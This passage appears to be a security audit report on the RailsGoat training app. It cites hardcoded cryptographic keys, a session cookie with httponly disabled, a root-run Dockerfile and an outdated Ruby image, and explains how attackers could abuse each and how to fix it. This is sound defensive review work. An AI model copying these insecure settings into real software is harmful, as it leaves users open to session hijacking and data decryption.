- **Explanation**: The access-token salt and the IV used for cryptographic operations are hardcoded as string literals in the source code. Anyone with access to the repository, a source-code leak, a packaged build, or version history can read these values. Because the salt is static, all access tokens derived from it are deterministically reproducible by an attacker, enabling offline token forgery or brute-force/rainbow-table attacks against hashed values. A hardcoded IV likewise defeats the semantic security of any encryption scheme that uses it (especially if reused across messages with the same key). Additionally, the IV value is 27 characters long, which is not a valid IV length for standard block ciphers (16 bytes for AES), suggesting it may actually be a key or that the crypto implementation misuses it — either way, the material must not be embedded in source. These values should be moved to environment variables or a secrets manager, rotated, and generated cryptographically randomly (unique random IV per encryption operation).

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
  15  else
  16    KEY = "123456789101112123456789101112123456789101112"
  17  end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source and committed to version control. Any developer, CI system, or artifact built from the repository can read and reuse this key. Because the `else` branch covers every environment except `production` (including `staging`, `test`, or any custom environment such as `RAILS_ENV=review`), the key will be used outside of local development whenever the environment name is not exactly `production`. An attacker who obtains the key (e.g., from the public repo or a leaked non-production deployment) can decrypt data or forge signed tokens (e.g., `secret_key_base`-style cookies) in any deployment that falls through this branch. The key should be provided via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie created without HttpOnly flag, enabling theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which instructs the browser to expose the `_railsgoat_session` cookie to client-side JavaScript via `document.cookie`. Any XSS vulnerability elsewhere in the application (or an injected third-party script) allows an attacker to read the session cookie and exfiltrate it, then replay it to hijack the victim's authenticated session. Because this is a cookie-based session store, the cookie contains the signed session data itself, so stealing it grants full account takeover without needing the victim's credentials. Setting `httponly: true` (the default) would prevent JavaScript from reading the cookie and significantly raise the bar for session hijacking.

## openshift-configs/Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The image never declares a `USER` directive, so the container's default user is `root` (uid 0). The `chgrp -R 0` / `chmod g+rwX` steps show the intent to support OpenShift's arbitrary-UID runtime, but on any non-OpenShift runtime (plain `docker run`, Kubernetes without `runAsNonRoot`, CI runners) the application executes with full root privileges inside the container. Combined with `chmod -R g+rwX` making every file group-writable, any code-execution or path-traversal bug in the app lets an attacker overwrite application code, the installed gems, or system files, and root in the container weakens seccomp/capability containment. Fix by adding `USER 1001` (or a non-root uid) at the end of the Dockerfile.

### [MEDIUM] EOL base image with known vulnerabilities (ruby:2.6.5)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image pins Ruby 2.6.5, a release from late 2019. Ruby 2.6 reached end-of-life in April 2022 and 2.6.5 specifically is affected by multiple published CVEs in the interpreter and bundled libraries (e.g., CVE-2020-25613 in WEBrick, ReDoS and object-injection issues fixed in later 2.6.x/3.x patch releases, plus numerous OpenSSL/libssl defects inherited from the old Debian base). Because the interpreter is never patched by `apt-get` (only build tools are installed), every container built from this image ships those known vulnerabilities. An attacker can exploit publicly documented interpreter/library flaws reachable through the application. Fix by rebasing on a supported Ruby (≥ 3.x) and rebuilding regularly.
